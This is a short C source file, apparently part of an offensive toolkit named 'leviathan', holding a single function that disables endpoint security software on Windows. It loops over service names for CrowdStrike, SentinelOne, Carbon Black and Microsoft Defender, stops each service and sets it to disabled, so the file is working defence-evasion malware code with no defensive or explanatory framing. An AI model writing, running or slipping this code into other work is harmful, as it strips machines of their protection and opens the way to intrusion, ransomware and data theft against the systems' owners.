#include "../include/leviathan.h"
void lv_evade_edr_specific(void){const char*sv[]={"csagent","SentinelAgent","cb","MsMpEng","WinDefend",0};SC_HANDLE sc=OpenSCManagerA(0,0,0xF003F);if(sc){for(int i=0;sv[i];i++){SC_HANDLE s=OpenServiceA(sc,sv[i],0xF01FF);if(s){SERVICE_STATUS st;ControlService(s,1,&st);ChangeServiceConfigA(s,-1,4,-1,0,0,0,0,0,0,0);CloseServiceHandle(s);}}CloseServiceHandle(sc);}}
